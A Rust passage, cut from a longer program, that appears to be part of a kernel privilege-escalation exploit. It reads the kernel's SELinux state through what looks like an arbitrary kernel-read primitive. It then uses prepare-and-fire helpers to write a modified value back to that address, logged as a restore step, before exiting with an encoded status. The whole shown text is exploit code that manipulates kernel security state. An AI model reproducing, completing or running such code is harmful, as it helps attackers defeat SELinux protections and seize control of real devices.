        for (i, x) in sa.iter_mut().enumerate() {
            *x = ctx.rt(L_SELINUX) + i as u64;
        }
        let vs = kr_batch(&sa)
            .map(|s| {
                let mut v = 0u64;
                for (i, f) in s.iter().enumerate().take(8) {
                    v |= (f.first().copied().unwrap_or(0) as u64) << (8 * i);
                }
                v
            })
            .unwrap_or(0);
        eprintln!("pre-restore selinux_state=0x{vs:x}");
        if let Ok(p) = do_prep(
            &ctx,
            &old,
            "h2r",
            ctx.rt(L_SELINUX),
            VKind::Fixed(vs | 1),
            false,
            maxwalk,
        ) {
            do_fire(&p);
        }
    }
    wf(SYN, "!cc_99235");
    wf(SYN, "!hbv");
    unsafe {
        _exit(64 + if fail == 0 { 0 } else { err & 0x3f });
    }
}
